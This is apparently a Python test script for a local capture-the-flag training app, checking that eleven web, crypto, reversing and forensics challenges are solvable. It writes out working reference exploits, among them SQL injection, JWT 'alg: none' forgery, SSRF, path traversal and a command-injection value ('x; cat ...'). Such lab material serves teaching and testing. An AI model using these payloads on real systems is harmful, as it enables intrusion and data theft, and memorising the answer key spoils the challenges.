"""Vérifie que chaque défi est résoluble (exploit de référence → flag). Lancer : python3 cibles/defis/test_app.py"""
import base64, json, os, re, subprocess, sys, tempfile, time, urllib.parse, urllib.request

NAMES = ["sqli", "idor", "jwt", "ssrf", "recon", "xor", "rsa", "reverse", "pcap", "lfi", "cmdi"]
d = tempfile.mkdtemp()
flags = {n: f"FLAG{{test-{n}-{os.urandom(4).hex()}}}" for n in NAMES}
for n, f in flags.items():
    open(f"{d}/{n}.txt", "w").write(f)
srv = subprocess.Popen([sys.executable, os.path.join(os.path.dirname(__file__), "app.py")], env={**os.environ, "FLAGS_DIR": d, "PORT": "18765"})
B = "http://127.0.0.1:18765"
get = lambda p, h={}: urllib.request.urlopen(urllib.request.Request(B + p, headers=h)).read()
try:
    for _ in range(50):
        try: get("/"); break
        except OSError: time.sleep(0.2)
    got = {}
    got["sqli"] = urllib.request.urlopen(B + "/sqli/login", b"user=admin'--&password=x").read().decode()
    got["idor"] = get("/idor/notes/1", {"Cookie": "session=guest-3"}).decode()
    e = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
    got["jwt"] = get("/jwt/admin", {"Authorization": f"Bearer {e({'alg': 'none'})}.{e({'role': 'admin'})}."}).decode()
    got["ssrf"] = get("/ssrf/fetch?url=" + urllib.parse.quote("http://127.0.0.1:9000/flag")).decode()
    path = re.search(r"Disallow: (\S+)", get("/robots.txt").decode())[1]
    got["recon"] = get(path + "config.php.bak").decode()
    ct = bytes.fromhex(get("/crypto/xor").decode()); key = bytes(a ^ b for a, b in zip(ct, b"FLAG{"))
    got["xor"] = bytes(c ^ key[i % 5] for i, c in enumerate(ct)).decode()
    r = json.loads(get("/crypto/rsa")); lo, hi = 0, 1 << 1000
    while lo < hi:
        m = (lo + hi) // 2
        lo, hi = (m + 1, hi) if m ** 3 < r["c"] else (lo, m)
    got["rsa"] = lo.to_bytes((lo.bit_length() + 7) // 8, "big").decode()
    k = json.loads(re.search(r"_ = (\[.*\])", get("/reverse/crackme.py").decode())[1])
    got["reverse"] = "".join(chr(next(c for c in range(256) if ((c * 7 + i) % 256) ^ 0x5A == v)) for i, v in enumerate(k))
    got["pcap"] = base64.b64decode(re.search(rb"Basic ([A-Za-z0-9+/=]+)\r", get("/forensics/capture.pcap"))[1]).decode()
    got["lfi"] = get("/lfi/download?file=" + urllib.parse.quote(f"../..{d}/lfi.txt")).decode()
    got["cmdi"] = get("/cmdi/ping?host=" + urllib.parse.quote(f"x; cat {d}/cmdi.txt")).decode()
    bad = [n for n in NAMES if flags[n] not in got[n]]
    assert not bad, {n: got[n][:200] for n in bad}
    print("OK : 11 défis résolubles")
finally:
    srv.kill()
